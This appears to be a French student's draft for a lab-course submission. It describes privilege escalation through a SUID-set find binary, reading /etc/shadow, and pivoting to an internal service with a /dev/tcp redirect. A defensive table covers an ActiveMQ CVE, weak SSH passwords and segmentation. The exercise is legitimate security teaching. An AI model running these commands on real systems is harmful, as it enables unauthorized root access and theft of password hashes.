# TP6 — Texte de remise Moodle (brouillon à personnaliser)

**Rendu exigé :** pour une mission, capture du **moment clé** + résultat obtenu + une phrase
mécanisme + défense. Ta trace complète est dans `traces-session.txt`.

## Option recommandée — M4 : escalade de privilèges via le SUID `find`

- **Capture à produire** (reproduire ~2 min) : depuis ta session SSH `jump@internal`,
  ```bash
  find / -perm -4000 2>/dev/null      # /usr/bin/find apparaît en SUID (anormal)
  find / -exec /bin/bash -p \; -quit  # shell root grâce au bit SUID de find
  id                                  # uid=1000(jump) ... euid=0(root)   ← LE moment clé
  head -n 1 /etc/shadow               # preuve d'accès root (fichier normalement interdit)
  ```
- Ta trace montre déjà exactement ces sorties (`euid=0(root)` + ligne shadow) — il manque juste la
  forme « capture d'écran ».

Phrase (à réécrire avec TES mots) :

> `find` était installé avec le bit **SUID** : exécuté, il tourne avec les droits root, et son
> option `-exec` me permet de lancer n'importe quelle commande avec ces mêmes droits — je passe donc
> d'un simple utilisateur à `euid=0(root)` et je lis `/etc/shadow`. Le mécanisme n'est pas une faille
> de `find` mais un **mauvais réglage** : ce binaire ne devrait jamais porter le bit SUID (liste
> connue, GTFOBins). Défense : auditer les binaires SUID (`find / -perm -4000`) et retirer celui-ci
> (`chmod u-s /usr/bin/find`), appliquer le moindre privilège, et surveiller l'apparition de shells
> root inattendus.

## Alternative — M5 : accès au service interne via la machine pivot

Depuis le shell root de `internal` (dual-homed) : `exec 3<>/dev/tcp/172.24.0.6/8080; cat <&3` →
réponse HTTP avec le flag. Phrase possible : une fois sur la machine à deux interfaces, son autre
segment devient atteignable — le service interne n'est protégé que par sa non-exposition ; la
défense est la **segmentation** (deny by default entre zones), pas l'obscurité de l'adresse IP.

## Mission 6 — parade + risque résiduel pour les 4 marches (en anglais, à adapter)

| Étape | Parade (mitigation) | Risque résiduel |
|---|---|---|
| ActiveMQ 5.17.3 exposé (CVE-2023-46604, KEV) | patcher/mettre à niveau ; ne pas exposer 61616/8161 hors besoin ; WAF/VPN devant | un jour de patch = fenêtre d'exploitation ; service zero-day non encore corrigé |
| Pivot via la machine dual-homed (`autoroute`) | segmentation stricte, deny by default entre zones, hôte à une seule interface quand possible | tout accès initial devient un point de pivot si les flux internes ne sont pas filtrés **entre** hosts |
| SSH `jump` devinable (mot de passe faible) | mots de passe longs et uniques + MFA + fail2ban + clés plutôt que mots de passe | credential stuffing lent contre le rate-limit ; réutilisation d'un mot de passe volé ailleurs |
| SUID `find` sur `internal` | audit SUID régulier, retirer les bits inutiles, durcissement (apparmor/namespace) | un nouveau binaire mal packagé ou une config logicielle peut réintroduire le même chemin |
